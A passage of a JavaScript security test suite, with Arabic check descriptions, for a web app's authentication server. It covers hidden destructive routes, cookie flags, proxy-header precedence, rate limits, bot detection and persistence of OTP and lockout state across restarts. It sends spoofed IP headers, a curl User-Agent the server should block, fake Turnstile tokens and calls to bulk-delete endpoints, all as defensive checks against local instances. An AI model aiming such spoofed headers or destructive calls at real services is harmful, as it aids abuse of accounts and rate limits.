      // 2.29 / 2.57 / 8.21 Destructive & test routes hidden (404) in production
      const d1 = await req(base, 'POST', '/api/auth/delete-all-accounts', {}, { 'x-live-test-secret': TEST_SECRET });
      const d2 = await req(base, 'POST', '/api/auth/clear-all-users', {});
      const d3 = await req(base, 'POST', '/api/auth/reset-all-server-accounts', {});
      const d4 = await req(base, 'POST', '/api/test/delete-user', { userId: pReg.user.id }, { 'x-live-test-secret': TEST_SECRET });
      record('2.29/2.57/8.21', 8, [d1, d2, d3, d4].every(r => r.status === 404),
        'إخفاء مسارات المسح الجماعي والاختبار كلياً في الإنتاج (404 حتى مع المفتاح السري)',
        [d1, d2, d3, d4].map(r => r.status).join(','));
    
      // 8.25 COOKIE_SAMESITE=strict honored on HTTPS
      const strictLogin = await req(base, 'POST', '/api/auth/login', { identifier: pReg.user.username, password: 'StrongPassword#123' }, { 'X-Forwarded-Proto': 'https' });
      const sc = getAllSetCookies(strictLogin.res).find(c => c.startsWith('sc_session=')) || '';
      record('8.25-samesite', 8, sc.includes('SameSite=Strict') && sc.includes('Secure'),
        'احترام إعداد COOKIE_SAMESITE=strict على HTTPS', `hasStrict=${sc.includes('SameSite=Strict')}, hasSecure=${sc.includes('Secure')}`);
    
      // 2.59 Short SESSION_SECRET in production must throw on startup
      const shortProc = spawn('node', [DIST_SERVER], {
        env: { ...process.env, PORT: '3199', NODE_ENV: 'production', SESSION_SECRET: 'too_short' },
        stdio: ['ignore', 'pipe', 'pipe']
      });
      let shortStderr = '';
      shortProc.stderr.on('data', d => { shortStderr += d.toString(); });
      const exitCode = await new Promise(resolve => {
        const t = setTimeout(() => { try { shortProc.kill('SIGKILL'); } catch {} resolve(-1); }, 4000);
        shortProc.once('exit', code => { clearTimeout(t); resolve(code); });
      });
      record('2.59-secret', 2, exitCode !== 0 && shortStderr.includes('SESSION_SECRET'),
        'رفض تشغيل الخادم في الإنتاج بمفتاح SESSION_SECRET أقل من 32 حرفاً', `exit=${exitCode}`);
    
      // 1.66-prod Verified account calling send-verify-otp returns alreadyVerified: true shortcut in production
      const pvReg = await registerApiUser(devBase, { displayName: 'ProdVer', username: `pver_${runId}`, email: `pver_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const pUsers = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'users.json'), 'utf8'));
      const pvIdx = pUsers.findIndex(u => u && u.id === pvReg.user.id);
      if (pvIdx >= 0) {
        pUsers[pvIdx].isEmailVerified = true;
        fs.writeFileSync(path.join(DATA_DIR, 'users.json'), JSON.stringify(pUsers, null, 2), 'utf8');
      }
      const pvLogin = await req(base, 'POST', '/api/auth/login', { identifier: pvReg.user.username, password: 'StrongPassword#123' });
      const pvCookie = extractCookie(pvLogin.res, 'sc_session');
      const pvAlready = await req(base, 'POST', '/api/auth/email/send-verify-otp', {}, { Cookie: pvCookie });
      record('1.66-prod', 1, pvAlready.status === 200 && pvAlready.json?.alreadyVerified === true,
        'إرجاع alreadyVerified: true مباشرة في الإنتاج للحساب الموثّق دون إرسال رمز جديد',
        `status=${pvAlready.status}, already=${pvAlready.json?.alreadyVerified}`);
    
      // 4.19/4.20-prod Automation UA blocked on change-email/request-otp & verify-email-change in production
      const pAutoEc = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `pe_${runId}@gmail.com` }, { Cookie: pvCookie, 'User-Agent': 'curl/8.0.1' });
      const pAutoVc = await req(base, 'POST', '/api/auth/verify-email-change', { otpCode: '123456' }, { 'User-Agent': 'curl/8.0.1' });
      record('4.19-prod', 4, pAutoEc.status === 403 && pAutoEc.json?.isBot === true,
        'حظر بصمة الأتمتة (curl) على مسار طلب تغيير البريد في الإنتاج', `HTTP ${pAutoEc.status}`);
      record('4.20-prod', 4, pAutoVc.status === 403 && pAutoVc.json?.isBot === true,
        'حظر بصمة الأتمتة (curl) على مسار تأكيد تغيير البريد verify-email-change في الإنتاج قبل فحص الجلسة', `HTTP ${pAutoVc.status}`);
    
      // 6.6-prod / 2.62-prod CSP headers on API (default-src 'none') & HTML (default-src 'self' + Turnstile), and malformed JSON error doesn't leak stack traces in production
      const pBadJson = await reqRaw(base, 'POST', '/api/auth/login', '{invalid_json');
      const pApiCsp = pBadJson.res.headers.get('content-security-policy') || '';
      const pHtml = await req(base, 'GET', '/');
      const pHtmlCsp = pHtml.res.headers.get('content-security-policy') || '';
      record('2.62/6.6-prod', 6,
        pBadJson.status === 400 && pBadJson.json?.success === false && !/at\s+\w+\s+\(/.test(pBadJson.text) &&
        pApiCsp.includes("default-src 'none'") && pApiCsp.includes("frame-ancestors 'none'") &&
        pHtml.status === 200 && pHtmlCsp.includes("default-src 'self'") && pHtmlCsp.includes('https://challenges.cloudflare.com'),
        'عدم تسريب Stack Trace في أخطاء الإنتاج وتفعيل ترويسات CSP الصارمة للـ API والواجهة (مع Turnstile)',
        `badJson=${pBadJson.status}/${pBadJson.json?.success}, apiCsp=${pApiCsp.includes("default-src 'none'")}, htmlCsp=${pHtmlCsp.includes("default-src 'self'")}`);
    
      // 4.15-prod-guard: x-skip-otp-cooldown MUST be ignored in production even with valid x-live-test-secret
      const pSkip1 = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `pskip1_${runId}@gmail.com` }, { Cookie: pvCookie, 'x-live-test-secret': TEST_SECRET, 'x-skip-otp-cooldown': 'true' });
      const pSkip2 = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `pskip2_${runId}@gmail.com` }, { Cookie: pvCookie, 'x-live-test-secret': TEST_SECRET, 'x-skip-otp-cooldown': 'true' });
      record('4.15-prod-guard', 4, (pSkip1.status === 200 || pSkip1.status === 503) && pSkip2.status === 429 && pSkip2.json?.reason === 'COOLDOWN',
        'تجاهل ترويسة x-skip-otp-cooldown كلياً في الإنتاج حتى مع وجود مفتاح الاختبار السري',
        `1st=${pSkip1.status}, 2nd=${pSkip2.status}/${pSkip2.json?.reason}`);
    }
    
    async function runGlobalRateLimitTest(base) {
      // 2.12 Spoofed X-Forwarded-For MUST be ignored when TRUST_PROXY is unset (rlSrv has TRUST_PROXY unset)
      // 2.13 GLOBAL_RATE_LIMIT_MAX_REQUESTS configured to 12 for fast deterministic verification
      const rlResponses = [];
      for (let i = 0; i < 14; i++) {
        rlResponses.push(await req(base, 'GET', '/api/posts', undefined, { 'X-Forwarded-For': `198.51.100.${i + 1}` }));
      }
      const exactRlOk =
        rlResponses.slice(0, 12).every(r => r.status === 200) &&
        rlResponses[12].status === 429 && rlResponses[12].json?.rateLimitExceeded === true &&
        rlResponses[13].status === 429 && rlResponses[13].json?.rateLimitExceeded === true;
      record('2.12/2.13-rl', 2, exactRlOk,
        'تجاهل X-Forwarded-For بدون TRUST_PROXY والحد العام لمعدل طلبات API (GLOBAL_RATE_LIMIT_MAX_REQUESTS=12 -> 429 من الطلب 13)',
        `12th=${rlResponses[11].status}, 13th=${rlResponses[12].status}/${rlResponses[12].json?.rateLimitExceeded}, 14th=${rlResponses[13].status}/${rlResponses[13].json?.rateLimitExceeded}`);
    }
    
    async function runNginxProxyPrecedenceTest(base) {
      // 2.63 TRUST_PROXY=nginx trusts x-real-ip and ignores spoofed cf-connecting-ip & x-vercel-forwarded-for
      const statuses = [];
      let eleventhRateLimited = false;
      for (let i = 0; i < 11; i++) {
        const r = await req(base, 'GET', '/api/posts', undefined, {
          'X-Real-IP': '198.51.100.77',
          'CF-Connecting-IP': `203.0.113.${i + 1}`,
          'X-Vercel-Forwarded-For': `203.0.113.${i + 21}`
        });
        statuses.push(r.status);
        if (i === 10) eleventhRateLimited = r.status === 429 && r.json?.rateLimitExceeded === true;
      }
      const rDiffReal = await req(base, 'GET', '/api/posts', undefined, {
        'X-Real-IP': '198.51.100.88',
        'CF-Connecting-IP': '203.0.113.11'
      });
      record('2.63', 2,
        statuses.slice(0, 10).every(s => s === 200) && eleventhRateLimited && rDiffReal.status === 200,
        'أولوية ترويسات IP في وضع TRUST_PROXY=nginx (اعتماد x-real-ip وتجاهل cf-connecting-ip وx-vercel-forwarded-for المزوّرتين)',
        `10th=${statuses[9]}, 11th=${statuses[10]}/${eleventhRateLimited}, diff=${rDiffReal.status}`);
    }
    
    async function runCloudflareProxyPrecedenceTest(base) {
      // 2.63-cloudflare TRUST_CLOUDFLARE_PROXY=true trusts cf-connecting-ip and ignores spoofed x-real-ip & x-vercel-forwarded-for
      const statuses = [];
      let eleventhRateLimited = false;
      for (let i = 0; i < 11; i++) {
        const r = await req(base, 'GET', '/api/posts', undefined, {
          'CF-Connecting-IP': '198.51.100.91',
          'X-Real-IP': `203.0.113.${i + 1}`,
          'X-Vercel-Forwarded-For': `203.0.113.${i + 21}`
        });
        statuses.push(r.status);
        if (i === 10) eleventhRateLimited = r.status === 429 && r.json?.rateLimitExceeded === true;
      }
      const rDiffCf = await req(base, 'GET', '/api/posts', undefined, {
        'CF-Connecting-IP': '198.51.100.92',
        'X-Real-IP': '203.0.113.11'
      });
      record('2.63-cloudflare', 2,
        statuses.slice(0, 10).every(s => s === 200) && eleventhRateLimited && rDiffCf.status === 200,
        'أولوية ترويسات IP في وضع TRUST_CLOUDFLARE_PROXY=true (اعتماد cf-connecting-ip وتجاهل الترويسات المزوّرة)',
        `10th=${statuses[9]}, 11th=${statuses[10]}/${eleventhRateLimited}, diff=${rDiffCf.status}`);
    }
    
    async function runTurnstileConfigTest(base) {
      // 6.3-turnstile When TURNSTILE_SITE_KEY & TURNSTILE_SECRET_KEY are set, bot-challenge reports turnstileRequired and verify-bot-challenge rejects missing & invalid turnstileToken (never fails open)
      const hdr = { 'X-Forwarded-For': '198.51.100.95', 'User-Agent': 'TurnstileTestUA/1.0' };
      const ch = await req(base, 'GET', '/api/auth/bot-challenge', undefined, hdr);
      await sleep(650);
      const noTs = await req(base, 'POST', '/api/auth/verify-bot-challenge', {
        challengeId: ch.json?.challengeId,
        answer: '10',
        elapsedMs: 800,
        telemetry: { elapsedMs: 800, keystrokes: 2 }
      }, hdr);
      const ch2 = await req(base, 'GET', '/api/auth/bot-challenge', undefined, { 'X-Forwarded-For': '198.51.100.96', 'User-Agent': 'TurnstileTestUA/1.0' });
      await sleep(650);
      const badTs = await req(base, 'POST', '/api/auth/verify-bot-challenge', {
        challengeId: ch2.json?.challengeId,
        answer: '10',
        turnstileToken: 'invalid_fake_turnstile_token',
        elapsedMs: 800,
        telemetry: { elapsedMs: 800, keystrokes: 2 }
      }, { 'X-Forwarded-For': '198.51.100.96', 'User-Agent': 'TurnstileTestUA/1.0' });
      const badTsMsg = String(badTs.json?.message || '');
      const badTsRejectedByTurnstile =
        (badTs.status === 403 && badTs.json?.isBot === true && badTsMsg.includes('خارجي')) ||
        (badTs.status === 503 && badTsMsg.includes('خارجي'));
      record('6.3-turnstile', 6,
        ch.status === 200 && ch.json?.turnstileRequired === true && ch.json?.turnstileSiteKey === '1x00000000000000000000AA' &&
        noTs.status === 403 && noTs.json?.isBot === true && String(noTs.json?.message || '').includes('Turnstile') &&
        badTsRejectedByTurnstile,
        'إلزام رمز Cloudflare Turnstile عند تفعيل مفاتيح TURNSTILE_* ورفض غيابه أو عدم صلاحيته (لا fail-open)',
        `req=${ch.json?.turnstileRequired}, siteKey=${Boolean(ch.json?.turnstileSiteKey)}, noToken=${noTs.status}/${String(noTs.json?.message || '').includes('Turnstile')}, badToken=${badTs.status}/${badTsRejectedByTurnstile}`);
    }
    
    async function main() {
      const snap = snapshotDataDir();
      writeCleanDataDir();
      const devSrv = startServerInstance({
        port: DEV_PORT,
        env: { NODE_ENV: 'development', TRUST_PROXY: 'true', GLOBAL_RATE_LIMIT_MAX_REQUESTS: '2000', LIVE_TEST_BOT_SECRET: TEST_SECRET }
      });
      const prodSrv = startServerInstance({
        port: PROD_PORT,
        env: {
          NODE_ENV: 'production',
          TRUST_PROXY: 'true',
          COOKIE_SAMESITE: 'strict',
          SESSION_SECRET: PROD_SESSION_SECRET,
          LIVE_TEST_BOT_SECRET: TEST_SECRET
        }
      });
      const rlSrv = startServerInstance({
        port: RL_PORT,
        env: { NODE_ENV: 'development', GLOBAL_RATE_LIMIT_MAX_REQUESTS: '12' }
      });
      const nginxSrv = startServerInstance({
        port: NGINX_PORT,
        env: { NODE_ENV: 'development', TRUST_PROXY: 'nginx', GLOBAL_RATE_LIMIT_MAX_REQUESTS: '10' }
      });
      const cfSrv = startServerInstance({
        port: 3197,
        env: { NODE_ENV: 'development', TRUST_CLOUDFLARE_PROXY: 'true', GLOBAL_RATE_LIMIT_MAX_REQUESTS: '10' }
      });
      const tsSrv = startServerInstance({
        port: 3198,
        env: {
          NODE_ENV: 'development',
          TRUST_PROXY: 'true',
          TURNSTILE_SITE_KEY: '1x00000000000000000000AA',
          TURNSTILE_SECRET_KEY: 'test_turnstile_secret'
        }
      });
    
      try {
        await Promise.all([
          waitForHealth(devSrv.base),
          waitForHealth(prodSrv.base),
          waitForHealth(rlSrv.base),
          waitForHealth(nginxSrv.base),
          waitForHealth(cfSrv.base),
          waitForHealth(tsSrv.base)
        ]);
        await runDevSuite(devSrv.base, devSrv.getLogs);
        await runProdSuite(prodSrv.base, devSrv.base);
        await runGlobalRateLimitTest(rlSrv.base);
        await runNginxProxyPrecedenceTest(nginxSrv.base);
        await runCloudflareProxyPrecedenceTest(cfSrv.base);
        await runTurnstileConfigTest(tsSrv.base);
      } finally {
        await Promise.all([devSrv.stop(), prodSrv.stop(), rlSrv.stop(), nginxSrv.stop(), cfSrv.stop(), tsSrv.stop()]);
      }
    
      // Dedicated restart & maintenance persistence suite (1.46/5.25/5.26, 8.13, 8.19, 2.47-retired)
      try {
        // 1.46 / 5.25 / 5.26: Pending OTPs & locks survive full server process restart
        const rs1 = startServerInstance({
          port: 3195,
          env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET }
        });
        await waitForHealth(rs1.base);
        const rsUser = await registerVerifiedApiUser(rs1.base, {
          displayName: 'Restart User',
          username: `rsu_${runId}`,
          email: `rsu_${runId}@gmail.com`,
          password: 'Restart#Password1'
        });
        const rsResetInit = await req(rs1.base, 'POST', '/api/auth/send-reset-otp', {
          email: rsUser.user.email
        }, { 'x-live-test-secret': TEST_SECRET });
        const rsResetOtp = rsResetInit.json?.devPreviewCode || '';
        // 6.5 / 6.12: Issue handshake (consume 1 check) + botChallenge before restart
        const rsHsRes = await req(rs1.base, 'POST', '/api/auth/handshake', {}, { 'X-Forwarded-For': '198.51.100.250', 'User-Agent': 'RestartBotUA/1.0' });
        const rsHsToken = rsHsRes.json?.handshakeToken || '';
        await req(rs1.base, 'GET', `/api/auth/check-availability?username=rscheck_${runId}`, undefined, {
          'x-handshake-token': rsHsToken,
          'X-Forwarded-For': '198.51.100.250',
          'User-Agent': 'RestartBotUA/1.0'
        });
        const rsChRes = await req(rs1.base, 'GET', '/api/auth/bot-challenge', undefined, { 'X-Forwarded-For': '198.51.100.250', 'User-Agent': 'RestartBotUA/1.0' });
        const rsChId = rsChRes.json?.challengeId || '';
        // 2.32-lock-persist: Lock password endpoint (update-profile username) on rs1 BEFORE restart
        const rsLockU = await registerApiUser(rs1.base, {
          displayName: 'Lock Persist',
          username: `rslck_${runId}`,
          email: `rslck_${runId}@gmail.com`,
          password: 'Lock#Password1'
        });
        let rsLock5Locked = false;
        for (let i = 0; i < 5; i++) {
          const lr = await req(rs1.base, 'POST', '/api/auth/update-profile', { username: `rslck_new_${runId}`, password: 'WrongPassword!' }, { Cookie: rsLockU.cookie });
          if (i === 4) rsLock5Locked = lr.status === 429 && lr.json?.rateLimitExceeded === true;
        }
        // 5.6-time-reopen users prepared on rs1
        const rsTrU = await registerApiUser(rs1.base, { displayName: 'TrustRe', username: `rstr_${runId}`, email: `rstr_${runId}@gmail.com`, password: 'Tr1#StrongPassword' }, { 'x-device-id': 'tr_dev_1', 'User-Agent': 'TrustReUA/1.0', 'X-Forwarded-For': '198.51.100.171' });
        const rsNdU = await registerApiUser(rs1.base, { displayName: 'NewDevRe', username: `rsnd_${runId}`, email: `rsnd_${runId}@gmail.com`, password: 'Nd1#StrongPassword' }, { 'x-device-id': 'orig_dev', 'User-Agent': 'OrigUA/1.0', 'X-Forwarded-For': '198.51.100.172' });
        const rsNdLogin = await req(rs1.base, 'POST', '/api/auth/login', { identifier: rsNdU.user.username, password: 'Nd1#StrongPassword' }, { 'x-device-id': 'new_dev', 'User-Agent': 'NewUA/1.0', 'X-Forwarded-For': '198.51.100.173' });
        const rsNdCookie = extractCookie(rsNdLogin.res, 'sc_session');
        const rsDel730U = await registerVerifiedApiUser(rs1.base, { displayName: 'Del730', username: `del730_${runId}`, email: `del730.${runId}@gmail.com`, password: 'Del730#Password1' });
        await req(rs1.base, 'POST', '/api/auth/delete-account/request-otp', { userId: rsDel730U.user.id, password: 'Del730#Password1' });
        for (let i = 0; i < 5; i++) {
          await req(rs1.base, 'POST', '/api/auth/delete-account', { userId: rsDel730U.user.id, password: 'Del730#Password1', otpCode: '000000' });
        }
        const rsExpVerU = await registerApiUser(rs1.base, { displayName: 'ExpVer', username: `expver_${runId}`, email: `expver_${runId}@gmail.com`, password: 'ExpVer#Password1' });
        const rsGraceU = await registerApiUser(rs1.base, { displayName: 'GraceU', username: `graceu_${runId}`, email: `graceu_${runId}@gmail.com`, password: 'Grace#Password1' });
        // Two distinct sessions for 2.34 500ms grace test
        const rsGraceL1 = await req(rs1.base, 'POST', '/api/auth/login', { identifier: rsGraceU.user.username, password: 'Grace#Password1' }, { 'x-device-id': 'gr_in' });
        const rsGraceL2 = await req(rs1.base, 'POST', '/api/auth/login', { identifier: rsGraceU.user.username, password: 'Grace#Password1' }, { 'x-device-id': 'gr_out' });
        const rsGraceCookieIn = extractCookie(rsGraceL1.res, 'sc_session');
        const rsGraceCookieOut = extractCookie(rsGraceL2.res, 'sc_session');
        // Seed 1 idle throttle entry (>30m) + 5005 active throttle entries to verify 8.13 cleanup/pruning on next flush
        await new Promise(r => setTimeout(r, 250));
        await rs1.stop();
    
        // Seed an email-less user while server is stopped to verify 7.18 emailMissing & preflight flags
        const usersPath = path.join(DATA_DIR, 'users.json');
        const diskUsers = JSON.parse(fs.readFileSync(usersPath, 'utf8'));
        const noEmailId = `noemail_718_${runId}`;
        diskUsers.push({ id: noEmailId, username: `noem_${runId}`, displayName: 'NoEmail718', email: '', isEmailVerified: false });
    
        const nowMs = Date.now();
        // 2.34-grace-500ms: Set passwordChangedAt and adjust session createdAt values
        const grIdx = diskUsers.findIndex(u => u && u.id === rsGraceU.user.id);
        if (grIdx >= 0) diskUsers[grIdx].passwordChangedAt = nowMs;
        const ev418Idx = diskUsers.findIndex(u => u && u.id === rsExpVerU.user.id);
        if (ev418Idx >= 0) diskUsers[ev418Idx].isEmailVerified = true;
        // 1.39/6.11-limits: Seed verified users so send-reset-otp reaches checkAndSetOtpRateLimit
        const rl180Em = `rl180_${runId}@gmail.com`;
        const rl300Em = `rl300_${runId}@gmail.com`;
        const rlHourEm = `rlhour_${runId}@gmail.com`;
        const rlDayEm = `rlday_${runId}@gmail.com`;
        for (const [tag, em] of [['rl180', rl180Em], ['rl300', rl300Em], ['rlhour', rlHourEm], ['rlday', rlDayEm]]) {
          diskUsers.push({ id: `u_${tag}_${runId}`, username: `${tag}_${runId}`, displayName: tag, email: em, isEmailVerified: true });
        }
        const sessPath = path.join(DATA_DIR, 'sessions.json');
        const diskSessions = JSON.parse(fs.readFileSync(sessPath, 'utf8'));
        const grTokIn = decodeURIComponent(rsGraceCookieIn.split('=').slice(1).join('='));
        const grTokOut = decodeURIComponent(rsGraceCookieOut.split('=').slice(1).join('='));
        const grHashIn = crypto.createHash('sha256').update(grTokIn).digest('hex');
        const grHashOut = crypto.createHash('sha256').update(grTokOut).digest('hex');
        const grPatchedOk = Boolean(diskSessions[grHashIn]) && Boolean(diskSessions[grHashOut]);
        if (diskSessions[grHashIn]) diskSessions[grHashIn].createdAt = nowMs - 300;
        if (diskSessions[grHashOut]) diskSessions[grHashOut].createdAt = nowMs - 1000;
        fs.writeFileSync(sessPath, JSON.stringify(diskSessions, null, 2), 'utf8');
    
        // 5.6-time-reopen:
        const trIdx = diskUsers.findIndex(u => u && u.id === rsTrU.user.id);
        const old24 = nowMs - (24 * 60 * 60 * 1000 + 10000);
        if (trIdx >= 0) {
          diskUsers[trIdx].passwordChangeEvents = [
            { at: old24, method: 'DIRECT', fpKey: '198.51.100.171::tr_dev_1::TrustReUA/1.0', isNewDeviceOrIp: false },
            { at: old24 + 10, method: 'DIRECT', fpKey: '198.51.100.171::tr_dev_1::TrustReUA/1.0', isNewDeviceOrIp: false },
            { at: old24 + 20, method: 'DIRECT', fpKey: '198.51.100.171::tr_dev_1::TrustReUA/1.0', isNewDeviceOrIp: false }
          ];
        }
        const ndIdx = diskUsers.findIndex(u => u && u.id === rsNdU.user.id);
        const old48 = nowMs - (48 * 60 * 60 * 1000 + 10000);
        const ndFp = '198.51.100.173::new_dev::NewUA/1.0';
        if (ndIdx >= 0) {
          diskUsers[ndIdx].knownDevices = { ...(diskUsers[ndIdx].knownDevices || {}), [ndFp]: old48 };
          diskUsers[ndIdx].passwordChangeEvents = [
            { at: old48, method: 'DIRECT', fpKey: ndFp, isNewDeviceOrIp: true }
          ];
        }
        fs.writeFileSync(usersPath, JSON.stringify(diskUsers, null, 2), 'utf8');
    
        const statePath = path.join(DATA_DIR, 'auth_security_state.json');
        const diskState = JSON.parse(fs.readFileSync(statePath, 'utf8'));
        const rsChAnswer = diskState.botChallenges?.[rsChId]?.answer;
        const rsHsUsedBefore = diskState.handshakes?.[rsHsToken]?.usedChecks;
        diskState.throttles = diskState.throttles || {};
        diskState.throttles['idle_old_entry_813'] = { failures: 2, lockedUntil: nowMs - 60000, lastAttemptAt: nowMs - (35 * 60 * 1000) };
        for (let i = 0; i < 5005; i++) {
          diskState.throttles[`flood_813_${i}`] = { failures: 1, lockedUntil: 0, lastAttemptAt: nowMs - (5005 - i) };
        }
        // Also mark a retired email to verify 2.47 skips alert for retired emails
        diskState.retiredEmails = diskState.retiredEmails || {};
        diskState.retiredEmails[rsUser.user.email] = new Date().toISOString();
        // Seed a pre-issued botToken to verify 6.5 botToken persistence & single-use across restart
        const rsSeedBotToken = `sc_bt_rs_persist_${runId}`;
        diskState.botTokens = diskState.botTokens || {};
        diskState.botTokens[rsSeedBotToken] = {
          token: rsSeedBotToken,
          ip: '198.51.100.251',
          userAgent: 'RestartBotUA/1.0',
          createdAt: nowMs,
          expiresAt: nowMs + 5 * 60 * 1000
        };
        // 1.57-caps: Seed 5,005 active dummy entries older than real restart entries so pruning drops dummy entries only
        diskState.handshakes = diskState.handshakes || {};
        diskState.botChallenges = diskState.botChallenges || {};
        for (let i = 0; i < 5005; i++) {
          const dummyTs = nowMs - 10_000_000 + i;
          diskState.handshakes[`sc_hs_cap_${i}`] = { token: `sc_hs_cap_${i}`, ip: '198.51.100.1', userAgent: 'CapUA', createdAt: dummyTs, expiresAt: nowMs + 600000, usedChecks: 0, maxChecks: 25 };
          diskState.botChallenges[`ch_cap_${i}`] = { id: `ch_cap_${i}`, answer: 5, ip: '198.51.100.1', userAgent: 'CapUA', createdAt: dummyTs, expiresAt: nowMs + 600000 };
          diskState.botTokens[`sc_bt_cap_${i}`] = { token: `sc_bt_cap_${i}`, ip: '198.51.100.1', userAgent: 'CapUA', createdAt: dummyTs, expiresAt: nowMs + 600000 };
        }
        // 1.36 / 7.7: Seed expired registration OTP for rs2 (remaining 4 flows are seeded & verified independently in expCases)
        const expRegEmail = `expreg_${runId}@gmail.com`;
        diskState.pendingRegistrations = diskState.pendingRegistrations || {};
        diskState.pendingRegistrations[expRegEmail] = { code: '111222', email: expRegEmail, canonicalEmail: expRegEmail, displayName: 'ExpReg', username: `expreg_${runId}`, passwordHash: 'x', createdAt: nowMs - 900000, expiresAt: nowMs - 1000, attempts: 0, resends: 0 };
        // 1.40-resends-cap: Seed pending registration with resends: 5
        const capResendEmail = `capres_${runId}@gmail.com`;
        diskState.pendingRegistrations[capResendEmail] = { code: '222333', email: capResendEmail, canonicalEmail: capResendEmail, displayName: 'CapRes', username: `capres_${runId}`, passwordHash: 'x', createdAt: nowMs, expiresAt: nowMs + 600000, attempts: 0, resends: 5 };
        // 7.30-cross-ip-lock: Seed OTP #2 on locked rsDel730U account to verify 6th attempt from rotating IP + Gmail alias stays 429
        diskState.pendingDeleteOtps = diskState.pendingDeleteOtps || {};
        diskState.pendingDeleteOtps[`del_uid:${rsDel730U.user.id}`] = { code: '777888', userId: rsDel730U.user.id, email: rsDel730U.user.email, canonicalEmail: `del730${runId}@gmail.com`, createdAt: nowMs, expiresAt: nowMs + 600000, attempts: 0 };
        // 1.39/6.11-limits: Seed otpRates for 180s cooldown, 300s cooldown, HOURLY_LIMIT (5/1h), DAILY_LIMIT (8/24h)
        diskState.otpRates = diskState.otpRates || {};
        diskState.otpRates[`global:${rl180Em}`] = { timestamps: [nowMs - 120000, nowMs - 5000], lastSentAt: nowMs - 5000 };
        diskState.otpRates[`global:${rl300Em}`] = { timestamps: [nowMs - 180000, nowMs - 120000, nowMs - 5000], lastSentAt: nowMs - 5000 };
        diskState.otpRates[`global:${rlHourEm}`] = { timestamps: [nowMs - 3000000, nowMs - 2400000, nowMs - 1800000, nowMs - 1200000, nowMs - 600000], lastSentAt: nowMs - 600000 };
        diskState.otpRates[`global:${rlDayEm}`] = { timestamps: Array.from({ length: 8 }, (_, i) => nowMs - (2 + i) * 3600000), lastSentAt: nowMs - 2 * 3600000 };
        fs.writeFileSync(statePath, JSON.stringify(diskState, null, 2), 'utf8');
    
        // Seed 8.19: 5001 active revoked tokens + 1 expired revoked token, keeping rsUser's active token as revoked #1
        const revPath = path.join(DATA_DIR, 'revoked_tokens.json');
        const revObj = fs.existsSync(revPath) ? JSON.parse(fs.readFileSync(revPath, 'utf8')) : {};
        const tok1Pair = rsUser.cookie;
        const tok1Val = tok1Pair.includes('=') ? decodeURIComponent(tok1Pair.split('=').slice(1).join('=')) : '';
        const futureExp = nowMs + 7 * 24 * 60 * 60 * 1000;
        const pastExp = nowMs - 60000;
        if (tok1Val) revObj[tok1Val] = futureExp;
        revObj['expired_tok_819'] = pastExp;
        for (let i = 0; i < 5001; i++) {
          revObj[`active_revoked_819_${i}`] = futureExp;
        }
        fs.writeFileSync(revPath, JSON.stringify(revObj), 'utf8');
    
        // Start fresh server instance against persisted disk state
        let exReg = null;
        const rs2 = startServerInstance({
          port: 3196,
          env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET }
        });
        try {
          await waitForHealth(rs2.base);
    
          // 1.36 / 7.7: Run register expired check first (persistSecurityState prunes remaining expired pending OTPs synchronously)
          exReg = await req(rs2.base, 'POST', '/api/auth/register-verify', { email: expRegEmail, otpCode: '111222' });
    
          // 4.18-reset-old-vs-new: Run BEFORE rsReLogin (which clears retiredEmails for the logged-in user's current email)
          const rs418Old = await req(rs2.base, 'POST', '/api/auth/send-reset-otp', { email: rsUser.user.email }, { 'X-Forwarded-For': '198.51.100.165' });
          const rs418New = await req(rs2.base, 'POST', '/api/auth/send-reset-otp', { email: rsExpVerU.user.email }, { 'X-Forwarded-For': '198.51.100.166' });
          record('4.18-reset-old-vs-new', 4,
            rs418Old.status === 200 && rs418Old.json?.emailSent === true && !rs418Old.json?.devPreviewCode &&
            (rs418New.status === 200 || rs418New.status === 503) && Boolean(rs418New.json?.devPreviewCode),
            'رفض send-reset-otp للبريد المتقاعد دون كشف ونجاحه للبريد النشط الموثّق',
            `old=${rs418Old.status}/${rs418Old.json?.emailSent}/${Boolean(rs418Old.json?.devPreviewCode)}, new=${rs418New.status}/${Boolean(rs418New.json?.devPreviewCode)}`);
    
          // 8.19: Token #1 must still be rejected as revoked, and logout triggers pruneExpiredRevokedTokens()
          const rsRevCheck = await req(rs2.base, 'GET', '/api/auth/me', undefined, { Cookie: rsUser.cookie });
          // Trigger a fresh login + logout to run persistSessionsStore() -> pruneExpiredRevokedTokens()
          const rsReLogin = await req(rs2.base, 'POST', '/api/auth/login', {
            identifier: rsUser.user.username,
            password: 'Restart#Password1'
          }, { 'x-live-test-secret': TEST_SECRET, 'x-inspect-security-alert': 'true', 'User-Agent': 'RetiredCheckUA/1.0' });
          const rsReCookie = extractCookie(rsReLogin.res, 'sc_session');
          await req(rs2.base, 'POST', '/api/auth/logout', {}, { Cookie: rsReCookie });
          await new Promise(r => setTimeout(r, 150));
    
          const revAfter = JSON.parse(fs.readFileSync(revPath, 'utf8'));
          const tok1StillRevoked = Boolean(tok1Val && revAfter[tok1Val] && revAfter[tok1Val] > Date.now());
          const expiredPruned = !('expired_tok_819' in revAfter);
          const countAfterPrune = Object.keys(revAfter).length;
          record('8.19', 8,
            rsRevCheck.status === 401 && rsRevCheck.json?.sessionRevoked === true &&
            tok1StillRevoked && expiredPruned && countAfterPrune > 5000,
            'عدم فقدان التوكنات المبطلة بعد تجاوز 5,000 توكن وحذف المنتهي فقط عند التنظيف',
            `status=${rsRevCheck.status}, tok1=${tok1StillRevoked}, expiredPruned=${expiredPruned}, count=${countAfterPrune}`);
    
          // 2.47-retired check
          record('2.47-retired', 2,
            rsReLogin.json?.securityAlertPreview?.wouldSend === false &&
            rsReLogin.json?.securityAlertPreview?.skippedReason === 'retired_email',
            'تخطي إرسال بريد تنبيه الدخول إذا كان البريد ضمن قائمة البريد المتقاعد',
            `reason=${rsReLogin.json?.securityAlertPreview?.skippedReason}`);
    
          // 2.32-lock-persist: Password endpoint lockout persists across full server restart
          const rsLockCheck = await req(rs2.base, 'POST', '/api/auth/update-profile', { username: `rslck_new2_${runId}`, password: 'Lock#Password1' }, { Cookie: rsLockU.cookie });
